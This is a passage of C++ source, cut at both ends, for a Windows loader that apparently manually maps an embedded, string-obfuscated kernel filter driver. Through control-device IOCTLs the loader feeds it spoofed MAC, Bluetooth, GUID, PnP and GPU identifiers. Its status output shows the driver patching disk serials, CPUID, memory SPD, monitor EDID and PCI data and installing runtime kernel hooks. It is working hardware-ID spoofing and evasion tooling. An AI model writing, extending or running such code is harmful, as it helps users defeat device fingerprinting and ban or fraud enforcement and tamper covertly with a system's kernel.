    for (int i = 0; i < 16; ++i) out.push_back(kHex[(h >> (60 - i * 4)) & 0xF]);
    return out;
}

// Seed-at-rest token v2 (shared with UEFI/PowerShell/CfgCtl/driver):
//   s2:<hex of seed_byte ^ key[i % klen] ^ ((i*0x3D + 0x5A) & 0xFF)>
// The plaintext seed is never written to the registry value.
static const char kSeedStoreKey[] = "hwidlab/seed-store/v1";

static void WipeString(std::wstring& s) {
    volatile wchar_t* p = const_cast<volatile wchar_t*>(s.data());
    for (size_t i = 0; i < s.size(); ++i) p[i] = 0;
    s.clear();
}
static void WipeString(std::string& s) {
    volatile char* p = const_cast<volatile char*>(s.data());
    for (size_t i = 0; i < s.size(); ++i) p[i] = 0;
    s.clear();
}

static std::wstring SeedTokenEncode(const std::wstring& seed) {
    static const char hex[] = "0123456789abcdef";
    size_t kl = sizeof(kSeedStoreKey) - 1;
    std::string out = "s2:";
    for (size_t i = 0; i < seed.size(); ++i) {
        unsigned char k = (unsigned char)kSeedStoreKey[i % kl] ^
                          (unsigned char)((i * 0x3D + 0x5A) & 0xFF);
        unsigned char c = (unsigned char)(seed[i] & 0x7F) ^ k;
        out.push_back(hex[c >> 4]);
        out.push_back(hex[c & 0x0F]);
    }
    std::wstring w(out.begin(), out.end());
    WipeString(out);
    return w;
}
static int HexValW(wchar_t c) {
    if (c >= L'0' && c <= L'9') return c - L'0';
    if (c >= L'a' && c <= L'f') return c - L'a' + 10;
    if (c >= L'A' && c <= L'F') return c - L'A' + 10;
    return -1;
}
static bool SeedTokenDecode(const std::wstring& tok, std::wstring* out) {
    if (!out) return false;
    out->clear();
    size_t kl = sizeof(kSeedStoreKey) - 1;
    if (tok.size() < 5 || tok[0] != L's' || tok[1] != L'2' || tok[2] != L':') return false;
    size_t hexlen = tok.size() - 3;
    if ((hexlen & 1u) || hexlen / 2 > 63) return false;
    size_t sl = hexlen / 2;
    std::wstring tmp;
    tmp.reserve(sl);
    for (size_t i = 0; i < sl; ++i) {
        int hi = HexValW(tok[3 + i * 2]);
        int lo = HexValW(tok[3 + i * 2 + 1]);
        if (hi < 0 || lo < 0) { WipeString(tmp); return false; }
        unsigned char k = (unsigned char)kSeedStoreKey[i % kl] ^
                          (unsigned char)((i * 0x3D + 0x5A) & 0xFF);
        wchar_t c = (wchar_t)(((hi << 4) | lo) ^ k);
        if (c < 0x20 || c > 0x7E) { WipeString(tmp); return false; }
        tmp.push_back(c);
    }
    if (tmp.empty()) { WipeString(tmp); return false; }
    *out = tmp;
    WipeString(tmp);
    return true;
}
static bool ReadSeedRegValue(std::wstring* seed) {
    if (!seed) return false;
    seed->clear();
    std::wstring raw;
    if (!RegGetString(HKEY_LOCAL_MACHINE, g_seedRegPath.c_str(), WDec(kEncSeedValue, sizeof(kEncSeedValue)).c_str(), &raw)) return false;
    bool ok = false;
    if (raw.size() > 3 && raw[0] == L's' && raw[1] == L'2' && raw[2] == L':') {
        ok = SeedTokenDecode(raw, seed);
    } else if (IsValidSeedW(raw)) {
        /* Legacy plaintext value (migration only; rewritten encoded on load). */
        *seed = raw;
        ok = true;
    }
    WipeString(raw);
    return ok && IsValidSeedW(*seed);
}
static std::wstring ReadStdinSeed() {
    HANDLE h = GetStdHandle(STD_INPUT_HANDLE);
    if (h == INVALID_HANDLE_VALUE || h == nullptr) return std::wstring();
    std::string bytes;
    char buf[256];
    for (;;) {
        DWORD got = 0;
        if (!ReadFile(h, buf, sizeof(buf), &got, nullptr) || got == 0) break;
        bytes.append(buf, got);
        if (bytes.size() >= 259) break;
    }
    while (!bytes.empty() && (bytes.back() == '\n' || bytes.back() == '\r' || bytes.back() == ' ' || bytes.back() == '\t')) bytes.pop_back();
    std::wstring out(bytes.begin(), bytes.end());
    WipeString(bytes);
    return out;
}

static bool RefreshFilterCtlPath() {
    std::wstring seed;
    if (!ReadSeedRegValue(&seed) || !IsValidSeedW(seed)) {
        WipeString(seed);
        g_filterCtlPath.clear();
        return false;
    }
    g_filterCtlPath = WDec(kEncCtlPathPrefix, sizeof(kEncCtlPathPrefix)) + DeriveCtlName(seed);
    WipeString(seed);
    return true;
}

static bool FilterCtlAnswers() {
    if (g_filterCtlPath.empty()) return false;
    HANDLE h = CreateFileW(g_filterCtlPath.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    CloseHandle(h);
    return true;
}

static bool GetFilterStats(OEMCFG_STATS* out) {
    if (g_filterCtlPath.empty()) return false;
    HANDLE h = CreateFileW(g_filterCtlPath.c_str(), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    OEMCFG_STATS st{};
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, OEMCFG_IOCTL_STATS, nullptr, 0, &st, sizeof(st), &ret, nullptr);
    CloseHandle(h);
    if (!ok) return false;
    if (out) *out = st;
    return true;
}

static uint32_t GpuMapFnv1a(const uint8_t* data, size_t len) {
    uint32_t h = 2166136261u;
    for (size_t i = 0; i < len; ++i) {
        h ^= data[i];
        h *= 16777619u;
    }
    return h;
}

static bool ConfigureGpuLiveMap(const std::wstring& seed, std::wstring* err) {
    std::wstring mapPath = WDec(kEncGpuMapPath, sizeof(kEncGpuMapPath));
    HANDLE h = CreateFileW(mapPath.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) {
        /* Absent map is valid (e.g. --skip-gpu or legacy journal); no live pairs. */
        return true;
    }
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart < 24 ||
        sz.QuadPart > (LONGLONG)(24 + OEMCFG_GPU_MAP_MAX * sizeof(OEMCFG_GPU_MAP_ENTRY))) {
        CloseHandle(h);
        if (err) *err = L"gpu live map invalid size";
        return false;
    }
    std::vector<uint8_t> raw((size_t)sz.QuadPart);
    DWORD got = 0;
    BOOL ok = ReadFile(h, raw.data(), (DWORD)raw.size(), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != raw.size()) {
        if (err) *err = L"gpu live map read failed";
        return false;
    }
    if (memcmp(raw.data(), "OCGPLM1\0", 8) != 0) {
        if (err) *err = L"gpu live map bad magic";
        return false;
    }
    auto rd32 = [&](size_t off) -> uint32_t {
        return (uint32_t)raw[off] | ((uint32_t)raw[off + 1] << 8) |
               ((uint32_t)raw[off + 2] << 16) | ((uint32_t)raw[off + 3] << 24);
    };
    const uint32_t version = rd32(8);
    const uint32_t count = rd32(12);
    const uint32_t crc = rd32(16);
    const uint32_t nvidiaChipId = rd32(20);
    if (version != 1 || count > OEMCFG_GPU_MAP_MAX) {
        if (err) *err = L"gpu live map bad header";
        return false;
    }
    const size_t bodyOff = 24;
    const size_t bodyLen = (size_t)count * sizeof(OEMCFG_GPU_MAP_ENTRY);
    if (raw.size() != bodyOff + bodyLen) {
        if (err) *err = L"gpu live map truncated";
        return false;
    }
    std::string seedAscii;
    for (wchar_t c : seed) seedAscii.push_back((char)c);
    if (seedAscii.empty()) return true;
    std::vector<uint8_t> body(raw.begin() + bodyOff, raw.end());
    for (size_t i = 0; i < body.size(); ++i) {
        const uint8_t key = (uint8_t)((uint8_t)seedAscii[i % seedAscii.size()] ^
                                      (uint8_t)(0x5A + (uint32_t)(i * 0x9D)));
        body[i] ^= key;
    }
    if (GpuMapFnv1a(body.data(), body.size()) != crc) {
        if (err) *err = L"gpu live map checksum mismatch";
        return false;
    }
    static OEMCFG_GPU_MAP map{};
    map.Count = 0;
    map.NvidiaChipId = nvidiaChipId ? nvidiaChipId : 0x0136u;
    for (uint32_t i = 0; i < count && i < OEMCFG_GPU_MAP_MAX; ++i) {
        OEMCFG_GPU_MAP_ENTRY e{};
        memcpy(&e, body.data() + (size_t)i * sizeof(e), sizeof(e));
        if (e.Kind != OEMCFG_GPU_MAP_KIND_TEXT && e.Kind != OEMCFG_GPU_MAP_KIND_UUID &&
            e.Kind != OEMCFG_GPU_MAP_KIND_PCI) continue;
        if (e.OrigLen == 0 || e.OrigLen > OEMCFG_GPU_MAP_STR_MAX ||
            e.DerivedLen == 0 || e.DerivedLen > OEMCFG_GPU_MAP_STR_MAX) continue;
        if (e.Kind == OEMCFG_GPU_MAP_KIND_UUID && (e.OrigLen != 16 || e.DerivedLen != 16)) continue;
        map.Entries[map.Count++] = e;
    }
    if (!RefreshFilterCtlPath() || g_filterCtlPath.empty()) {
        if (err) *err = L"gpu live map control path unavailable";
        return false;
    }
    HANDLE ctl = CreateFileW(g_filterCtlPath.c_str(), GENERIC_READ | GENERIC_WRITE,
                             FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING,
                             FILE_ATTRIBUTE_NORMAL, nullptr);
    if (ctl == INVALID_HANDLE_VALUE) {
        if (err) *err = L"gpu live map control open failed";
        return false;
    }
    DWORD ret = 0;
    const DWORD inSize = (DWORD)(2 * sizeof(uint32_t) + (size_t)map.Count * sizeof(OEMCFG_GPU_MAP_ENTRY));
    BOOL sent = DeviceIoControl(ctl, OEMCFG_IOCTL_GPU_MAP, &map, inSize, nullptr, 0, &ret, nullptr);
    CloseHandle(ctl);
    if (!sent) {
        if (err) *err = L"gpu live map IOCTL failed";
        return false;
    }
    return true;
}

static bool SendFilterIoctl(ULONG code, const void* in, DWORD inLen, void* out, DWORD outLen, DWORD* ret) {
    if (g_filterCtlPath.empty()) return false;
    HANDLE h = CreateFileW(g_filterCtlPath.c_str(), GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    DWORD bytes = 0;
    BOOL ok = DeviceIoControl(h, code, const_cast<void*>(in), inLen, out, outLen, &bytes, nullptr);
    CloseHandle(h);
    if (ret) *ret = bytes;
    return ok != FALSE;
}

static bool HexDecodeString(const std::string& hex, std::vector<uint8_t>& out) {
    out.clear();
    if (hex.size() % 2 != 0) return false;
    for (size_t i = 0; i < hex.size(); i += 2) {
        auto nib = [](char c) -> int {
            if (c >= '0' && c <= '9') return c - '0';
            if (c >= 'a' && c <= 'f') return c - 'a' + 10;
            if (c >= 'A' && c <= 'F') return c - 'A' + 10;
            return -1;
        };
        int hi = nib(hex[i]), lo = nib(hex[i + 1]);
        if (hi < 0 || lo < 0) return false;
        out.push_back((uint8_t)((hi << 4) | lo));
    }
    return true;
}

static bool ParseMac12Bytes(const std::string& text, uint8_t out[6]) {
    std::string hex;
    for (char c : text) { if (c != ':' && c != '-') hex.push_back(c); }
    std::vector<uint8_t> raw;
    if (hex.size() != 12 || !HexDecodeString(hex, raw) || raw.size() != 6) return false;
    memcpy(out, raw.data(), 6);
    return true;
}

static bool ParseGuidTextMem(const std::string& in, uint8_t out[16]) {
    std::string s = in;
    if (!s.empty() && s.front() == '{') s.erase(s.begin());
    if (!s.empty() && s.back() == '}') s.pop_back();
    if (s.size() != 36) return false;
    uint8_t canonical[16]{};
    int nib = 0, hi = 0, bi = 0;
    for (size_t i = 0; i < s.size(); ++i) {
        char c = s[i];
        if (i == 8 || i == 13 || i == 18 || i == 23) { if (c != '-') return false; continue; }
        int v = -1;
        if (c >= '0' && c <= '9') v = c - '0';
        else if (c >= 'a' && c <= 'f') v = c - 'a' + 10;
        else if (c >= 'A' && c <= 'F') v = c - 'A' + 10;
        if (v < 0) return false;
        if ((nib & 1) == 0) hi = v;
        else { if (bi >= 16) return false; canonical[bi++] = (uint8_t)((hi << 4) | v); }
        ++nib;
    }
    if (bi != 16) return false;
    out[0] = canonical[3]; out[1] = canonical[2]; out[2] = canonical[1]; out[3] = canonical[0];
    out[4] = canonical[5]; out[5] = canonical[4];
    out[6] = canonical[7]; out[7] = canonical[6];
    memcpy(out + 8, canonical + 8, 8);
    return true;
}

static std::vector<std::string> SplitLines(const std::string& text) {
    std::vector<std::string> lines;
    size_t pos = 0;
    while (pos <= text.size()) {
        size_t end = text.find('\n', pos);
        if (end == std::string::npos) end = text.size();
        std::string line = text.substr(pos, end - pos);
        while (!line.empty() && (line.back() == '\r' || line.back() == ' ' || line.back() == '\t')) line.pop_back();
        lines.push_back(line);
        if (end == text.size()) break;
        pos = end + 1;
    }
    return lines;
}

static std::string WideAscii(const std::wstring& w) {
    std::string out;
    for (wchar_t c : w) { if (c < 0x20 || c > 0x7E) return std::string(); out.push_back((char)c); }
    return out;
}

/* Read and validate the encrypted netplan sidecar written by netcfg.ps1.
 * Format:
 *   # netplan v1
 *   # seed <hex UTF-8 seed bytes>
 *   <base64(XOR-chained(plaintext lines))>
 * Plaintext line: TYPE|flagsHex|original|spoof|guid
 *   MAC/BT: 12-hex addresses; GUID: canonical text; PNP: ASCII hardware id. */
static bool ParseNetPlanFile(const std::wstring& path, const std::wstring& seed,
                             std::vector<OEMCFG_NET_ENTRY>& entries, uint32_t& planFlags) {
    entries.clear();
    planFlags = 0;
    HANDLE h = CreateFileW(path.c_str(), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                           nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return true;  // no plan => no live net patch
    LARGE_INTEGER sz{};
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart <= 0 || sz.QuadPart > 1024 * 1024) {
        CloseHandle(h);
        return false;
    }
    std::string raw((size_t)sz.QuadPart, '\0');
    DWORD got = 0;
    BOOL ok = ReadFile(h, raw.data(), (DWORD)raw.size(), &got, nullptr);
    CloseHandle(h);
    if (!ok || got != raw.size()) return false;
    auto lines = SplitLines(raw);
    if (lines.size() < 3 || lines[0] != "# netplan v1") return false;
    if (lines[1].rfind("# seed ", 0) != 0) return false;
    std::vector<uint8_t> seedBytes;
    if (!HexDecodeString(lines[1].substr(7), seedBytes)) return false;
    std::string seedAscii = WideAscii(seed);
    if (seedAscii.empty() ||
        std::string(seedBytes.begin(), seedBytes.end()) != seedAscii) return false;
    std::string blob;
    for (size_t i = 2; i < lines.size(); ++i) blob += lines[i];
    std::vector<uint8_t> decoded;
    if (!Base64Decode(blob, decoded) || decoded.empty()) return false;
    std::vector<uint8_t> plain = NetPlanXor(seedAscii, decoded);
    std::string text(plain.begin(), plain.end());
    auto plines = SplitLines(text);
    for (const std::string& line : plines) {
        if (line.empty()) continue;
        std::vector<std::string> f;
        size_t start = 0;
        while (true) {
            size_t p = line.find('|', start);
            if (p == std::string::npos) { f.push_back(line.substr(start)); break; }
            f.push_back(line.substr(start, p - start));
            start = p + 1;
        }
        if (f.size() < 5) return false;
        if (entries.size() >= OEMCFG_NET_MAX_ENTRIES) break;
        OEMCFG_NET_ENTRY e{};
        e.Flags = (uint32_t)strtoul(f[1].c_str(), nullptr, 16);
        if (f[0] == "MAC" || f[0] == "BT") {
            if (f[2].size() != 12 || f[3].size() != 12) return false;
            if (!ParseMac12Bytes(f[2], e.Original) || !ParseMac12Bytes(f[3], e.Spoof)) return false;
            e.Kind = (f[0] == "BT") ? OEMCFG_NET_KIND_BLUETOOTH_RADIO : OEMCFG_NET_KIND_MAC;
            e.OriginalLen = 6;
            e.SpoofLen = 6;
            if (e.Kind == OEMCFG_NET_KIND_BLUETOOTH_RADIO) planFlags |= OEMCFG_NET_PLAN_FLAG_BLUETOOTH;
            else planFlags |= OEMCFG_NET_PLAN_FLAG_MAC;
        } else if (f[0] == "GUID") {
            if (!ParseGuidTextMem(f[2], e.Original) || !ParseGuidTextMem(f[3], e.Spoof)) return false;
            e.Kind = OEMCFG_NET_KIND_GUID;
            e.OriginalLen = 16;
            e.SpoofLen = 16;
            planFlags |= OEMCFG_NET_PLAN_FLAG_GUID;
        } else if (f[0] == "PNP") {
            if (f[2].empty() || f[2].size() != f[3].size() || f[2].size() > OEMCFG_NET_STR_MAX) return false;
            memcpy(e.Original, f[2].data(), f[2].size());
            memcpy(e.Spoof, f[3].data(), f[3].size());
            e.Kind = OEMCFG_NET_KIND_PNP;
            e.OriginalLen = (uint8_t)f[2].size();
            e.SpoofLen = (uint8_t)f[3].size();
            planFlags |= OEMCFG_NET_PLAN_FLAG_PNP;
        } else {
            return false;
        }
        if (f[4].size() >= 36 && (f[4].size() == 36 || f[4].size() == 38)) {
            (void)ParseGuidTextMem(f[4], e.Guid);
        }
        entries.push_back(e);
    }
    return true;
}

static bool ApplyNetPlanFromFile(const std::wstring& seed, uint32_t* outCount, uint32_t* outFlags) {
    if (outCount) *outCount = 0;
    if (outFlags) *outFlags = 0;
    if (g_netPlanPath.empty()) return true;
    std::vector<OEMCFG_NET_ENTRY> entries;
    uint32_t flags = 0;
    if (!ParseNetPlanFile(g_netPlanPath, seed, entries, flags)) return false;
    if (entries.empty()) return true;
    OEMCFG_NET_PLAN_HEADER hdr{};
    hdr.Magic = OEMCFG_NET_MAGIC;
    hdr.Version = OEMCFG_NET_VERSION;
    hdr.Flags = flags;
    hdr.Count = (uint32_t)entries.size();
    std::vector<uint8_t> buf(sizeof(hdr) + entries.size() * sizeof(OEMCFG_NET_ENTRY));
    memcpy(buf.data(), &hdr, sizeof(hdr));
    memcpy(buf.data() + sizeof(hdr), entries.data(), entries.size() * sizeof(OEMCFG_NET_ENTRY));
    DWORD ret = 0;
    if (!SendFilterIoctl(OEMCFG_IOCTL_NET_APPLY, buf.data(), (DWORD)buf.size(), nullptr, 0, &ret))
        return false;
    if (outCount) *outCount = (uint32_t)entries.size();
    if (outFlags) *outFlags = flags;
    return true;
}

static bool RestoreNetLive() {
    if (g_filterCtlPath.empty()) return true;
    DWORD ret = 0;
    return SendFilterIoctl(OEMCFG_IOCTL_NET_RESTORE, nullptr, 0, nullptr, 0, &ret);
}

static bool GetNetStatus(OEMCFG_NET_STATUS* out) {
    OEMCFG_NET_STATUS st{};
    DWORD ret = 0;
    if (g_filterCtlPath.empty()) return false;
    if (!SendFilterIoctl(OEMCFG_IOCTL_NET_STATUS, nullptr, 0, &st, sizeof(st), &ret)) return false;
    if (st.Magic != OEMCFG_NET_STATUS_MAGIC) return false;
    if (out) *out = st;
    return true;
}

static bool LoadFilter(const std::wstring& /*driverPath*/, const std::wstring& seed, std::wstring* err) {
    if (!IsValidSeedW(seed)) {
        *err = L"invalid seed: must be 1-63 printable ASCII characters (no control/newline/NUL)";
        return false;
    }
    if (!EnablePrivilege(SE_DEBUG_NAME) || !EnablePrivilege(SE_LOAD_DRIVER_NAME)) {
        *err = L"failed to enable driver load privileges";
        return false;
    }
    std::wstring requestedPath = WDec(kEncCtlPathPrefix, sizeof(kEncCtlPathPrefix)) + DeriveCtlName(seed);
    g_filterCtlPath = requestedPath;
    if (FilterCtlAnswers()) {
        *err = L"module already loaded in this boot (reboot required)";
        return false;
    }
    if (RefreshFilterCtlPath() && g_filterCtlPath != requestedPath && FilterCtlAnswers()) {
        g_filterCtlPath = requestedPath;
        *err = L"module already loaded in this boot (reboot required)";
        return false;
    }
    g_filterCtlPath = requestedPath;
    DeleteRegTree(HKEY_LOCAL_MACHINE, g_oldFilterRegPath.c_str());
    DeleteRegTree(HKEY_LOCAL_MACHINE, g_legacySeedKey.c_str());
    {
        std::wstring valName = WDec(kEncSeedValue, sizeof(kEncSeedValue));
        DeleteRegValue(HKEY_LOCAL_MACHINE, g_seedRegPath.c_str(), valName.c_str());
        std::wstring token = SeedTokenEncode(seed);
        bool wrote = RegSetString(HKEY_LOCAL_MACHINE, g_seedRegPath.c_str(), valName.c_str(), token);
        WipeString(token);
        if (!wrote) {
            *err = L"failed to write seed";
            return false;
        }
    }
    std::vector<uint8_t> filterImage;
    if (!DecodeBlob(kEmbeddedFilter, kEmbeddedFilterSize, filterImage)) {
        *err = L"embedded image missing";
        return false;
    }
    uint64_t mappedBase = 0;
    if (!MapFilterDriver(filterImage, err, &mappedBase)) return false;
    if (!FilterCtlAnswers()) {
        *err = L"image mapped but control path did not answer";
        return false;
    }
    if (!ConfigureGpuLiveMap(seed, err)) return false;
    std::wstring mapFmt = WDec(kEncManualMapFmt, sizeof(kEncManualMapFmt));
    wprintf(mapFmt.c_str(), (unsigned long long)mappedBase);
    {
        uint32_t netCount = 0, netFlags = 0;
        if (!ApplyNetPlanFromFile(seed, &netCount, &netFlags)) {
            *err = L"netplan apply failed (invalid plan or filter rejected patch)";
            return false;
        }
        OEMCFG_NET_STATUS ns{};
        bool haveNs = GetNetStatus(&ns);
        wprintf(L"net_live_plan=%u net_live_flags=0x%X net_live_active=%ls net_live_sites=%u\n",
                netCount, netFlags,
                (haveNs && ns.Active) ? L"True" : L"False",
                haveNs ? ns.Sites : 0u);
    }
    return true;
}

static bool RestoreRuntimeHooks() {
    if (g_filterCtlPath.empty()) return false;
    HANDLE h = CreateFileW(g_filterCtlPath.c_str(), GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr, OPEN_EXISTING,
                           FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE || !h) return false;
    uint32_t restored = 0;
    DWORD ret = 0;
    BOOL ok = DeviceIoControl(h, OEMCFG_IOCTL_RUNTIME_RESTORE, nullptr, 0,
                              &restored, sizeof(restored), &ret, nullptr);
    CloseHandle(h);
    return ok != FALSE && restored != 0;
}

static bool UnloadFilter(bool removeService) {
    // Never detach/delete live storage-stack filter devices: volume/partmgr and
    // cached handles may still reference them, which corrupts filesystem I/O
    // and can kill critical processes (csrss 0xEF). The filter stays attached
    // until reboot; this command only marks/cleans the service registration.
    // Runtime hooks/data patches are restored live via the control device when
    // present (they are independent of the storage stack and guard-checked).
    RestoreRuntimeHooks();
    // Live network cache patches are restore-safe and are reverted now.
    if (!g_filterCtlPath.empty()) {
        DWORD ret = 0;
        (void)SendFilterIoctl(OEMCFG_IOCTL_NET_RESTORE, nullptr, 0, nullptr, 0, &ret);
    }
    if (removeService) {
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_oldFilterRegPath.c_str());
        DeleteRegTree(HKEY_LOCAL_MACHINE, g_legacySeedKey.c_str());
        std::wstring valName = WDec(kEncSeedValue, sizeof(kEncSeedValue));
        DeleteRegValue(HKEY_LOCAL_MACHINE, g_seedRegPath.c_str(), valName.c_str());
    }
    return true;
}

static void PrintUsage() {
    std::wstring usage = WDec(kEncUsage, sizeof(kEncUsage));
    wprintf(L"%ls", usage.c_str());
}

int wmain(int argc, wchar_t** argv) {
    InitLoaderStrings();
    InitNtdll();
    DeleteFileW(g_loaderLogPath.c_str());
    if (argc < 2) { PrintUsage(); return 2; }
    std::wstring cmd = argv[1];

    if (cmd == L"status") {
        RefreshFilterCtlPath();
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
        wprintf(L"driver_loaded=%ls module_loaded=%ls attached=%u\n",
                attached ? L"True" : L"False", have ? L"True" : L"False",
                have ? st.attached_count : 0u);
        return attached ? 0 : 1;
    }
    if (cmd == L"stats") {
        RefreshFilterCtlPath();
        OEMCFG_STATS st{};
        if (!GetFilterStats(&st)) {
            wprintf(L"driver_loaded=False\n");
            return 1;
        }
        wprintf(L"driver_loaded=%ls total=%u storage_query=%u device_prop=%u unique_id=%u device_id=%u protocol=%u patch_requests=%u patch_completed=%u code_count=%u codes=",
                st.attached_count ? L"True" : L"False",
                st.total_dev_control, st.storage_query, st.prop_device, st.prop_unique_id,
                st.prop_device_id, st.prop_protocol, st.patch_requests, st.patch_completed, st.code_count);
        for (int i = 0; i < 8; ++i) wprintf(L"%s0x%X", i ? L"," : L"", st.last_codes[i]);
        wprintf(L" attached=%u detached=%u prop_count=%u prop_ids=",
                st.attached_count, st.detached, st.prop_count);
        for (int i = 0; i < 8; ++i) wprintf(L"%s0x%X", i ? L"," : L"", st.prop_ids[i]);
        wprintf(L" prop_qtypes=");
        for (int i = 0; i < 8; ++i) wprintf(L"%s0x%X", i ? L"," : L"", st.prop_qtypes[i]);
        wprintf(L" spaceport_attached=%u spaceport_info=%u spaceport_list=%u spaceport_patched=%u\n",
                st.spaceport_attached, st.spaceport_drive_info,
                st.spaceport_drive_list, st.spaceport_patched);
        wprintf(L" attached_dynamic=%u attached_pnp=%u attached_retry=%u attach_attempts=%u attach_duplicates=%u attach_failed=%u pnp_notify_registered=%u pnp_notify_events=%u spaceport_retries=%u\n",
                st.attached_dynamic, st.attached_pnp, st.attached_retry,
                st.attach_attempts, st.attach_duplicates, st.attach_failed,
                st.pnp_notify_registered, st.pnp_notify_events, st.spaceport_retries);
        wprintf(L" protocol_cmd_requests=%u protocol_cmd_patched=%u scsi_ata_patched=%u vpd89_patched=%u\n",
                st.protocol_cmd_requests, st.protocol_cmd_patched,
                st.scsi_ata_patched, st.vpd89_patched);
        wprintf(L" runtime_magic=0x%X runtime_version=%u runtime_arch_supported=%u runtime_selftest=%u runtime_selftest_hook=%u runtime_selftest_patch=%u runtime_resolver_ok=%u runtime_hooks_installed=%u runtime_hooks_removed=%u runtime_hooks_active=%u runtime_patches_active=%u runtime_guard_rejects=%u runtime_restore_all_ok=%u runtime_last_status=%d\n",
                st.runtime_magic, st.runtime_version, st.runtime_arch_supported,
                st.runtime_selftest_ok, st.runtime_selftest_hook_ok,
                st.runtime_selftest_patch_ok, st.runtime_resolver_ok, st.runtime_hooks_installed,
                st.runtime_hooks_removed, st.runtime_hooks_active,
                st.runtime_patches_active, st.runtime_guard_rejects,
                st.runtime_restore_all_ok, (int32_t)st.runtime_last_status);
        wprintf(L" cpuid_hook_active=%u cpuid_requests=%u cpuid_patched=%u spd_cache_slots=%u spd_reads_served=%u spd_patched=%u\n",
                st.cpuid_hook_active, st.cpuid_requests, st.cpuid_patched,
                st.spd_cache_slots, st.spd_reads_served, st.spd_patched);
        wprintf(L" proc_features_active=%u proc_features_restored=%u\n",
                st.proc_features_active, st.proc_features_restored);
        wprintf(L" spaceport_id_entries=%u raw_reads_patched=%u raw_reads_buffered=%u raw_reads_chained=%u raw_reads_skipped=%u gpt_cache_hits=%u ata_wwwn_patched=%u nvme_ieee_patched=%u\n",
                st.spaceport_id_entries, st.raw_reads_patched, st.raw_reads_buffered,
                st.raw_reads_chained, st.raw_reads_skipped, st.gpt_cache_hits,
                st.ata_wwwn_patched, st.nvme_ieee_patched);
        wprintf(L" gpu_map_entries=%u pci_attached=%u gpu_vendor_attached=%u monitor_attached=%u\n",
                st.gpu_map_entries, st.pci_attached, st.gpu_vendor_attached, st.monitor_attached);
        wprintf(L" gpu_live_ioctls=%u gpu_live_patched=%u monitor_ioctls=%u monitor_ioctl_patched=%u gpu_pnp_ids_patched=%u monitor_pnp_ids_patched=%u pci_config_reads=%u pci_config_patched=%u monitor_edid_patched=%u gpu_attach_retries=%u\n",
                st.gpu_live_ioctls, st.gpu_live_patched, st.monitor_ioctls,
                st.monitor_ioctl_patched, st.gpu_pnp_ids_patched,
                st.monitor_pnp_ids_patched, st.pci_config_reads,
                st.pci_config_patched, st.monitor_edid_patched,
                st.gpu_attach_retries);
        wprintf(L" net_live_active=%u net_plan_entries=%u net_plan_flags=0x%X net_sites=%u net_mac_sites=%u net_bt_sites=%u net_guid_sites=%u net_pnp_sites=%u net_restore_writes=%u net_failed=%u net_scan_blocks=%u\n",
                st.net_live_active, st.net_plan_entries, st.net_plan_flags, st.net_sites,
                st.net_mac_sites, st.net_bt_sites, st.net_guid_sites, st.net_pnp_sites,
                st.net_restore_writes, st.net_failed, st.net_scan_blocks);
        return st.attached_count > 0 ? 0 : 1;
    }
    if (cmd == L"net-status") {
        RefreshFilterCtlPath();
        OEMCFG_NET_STATUS ns{};
        if (!GetNetStatus(&ns)) { wprintf(L"net_live_active=False net_status_ok=False\n"); return 1; }
        wprintf(L"net_live_active=%ls net_plan_entries=%u net_plan_flags=0x%X net_sites=%u net_mac_sites=%u net_bt_sites=%u net_guid_sites=%u net_pnp_sites=%u net_restore_writes=%u net_failed=%u net_scan_blocks=%u\n",
                ns.Active ? L"True" : L"False", ns.PlanEntries, ns.PlanFlags, ns.Sites,
                ns.MacSites, ns.BluetoothSites, ns.GuidSites, ns.PnpSites,
                ns.RestoreWrites, ns.Failed, ns.ScanBlocks);
        return ns.Active ? 0 : 1;
    }
    if (cmd == L"net-restore") {
        RefreshFilterCtlPath();
        bool ok = RestoreNetLive();
        wprintf(L"net_restore_ok=%ls\n", ok ? L"True" : L"False");
        return ok ? 0 : 1;
    }
    if (cmd == L"net-apply") {
        std::wstring seed;
        std::wstring valName = WDec(kEncSeedValue, sizeof(kEncSeedValue));
        if (!RegGetString(HKEY_LOCAL_MACHINE, g_seedRegPath.c_str(), valName.c_str(), &seed) || !IsValidSeedW(seed)) {
            wprintf(L"error: no active seed for netplan\n");
            return 1;
        }
        RefreshFilterCtlPath();
        uint32_t count = 0, flags = 0;
        if (!ApplyNetPlanFromFile(seed, &count, &flags)) {
            wprintf(L"error: netplan apply failed\n");
            return 1;
        }
        OEMCFG_NET_STATUS ns{};
        bool haveNs = GetNetStatus(&ns);
        wprintf(L"net_live_plan=%u net_live_flags=0x%X net_live_active=%ls net_live_sites=%u\n",
                count, flags, (haveNs && ns.Active) ? L"True" : L"False", haveNs ? ns.Sites : 0u);
        return 0;
    }
    if (cmd == L"unload" || cmd == L"remove") {
        RefreshFilterCtlPath();
        bool ok = UnloadFilter(cmd == L"remove");
        OEMCFG_STATS st{};
        bool have = GetFilterStats(&st);
        bool attached = have && st.attached_count > 0;
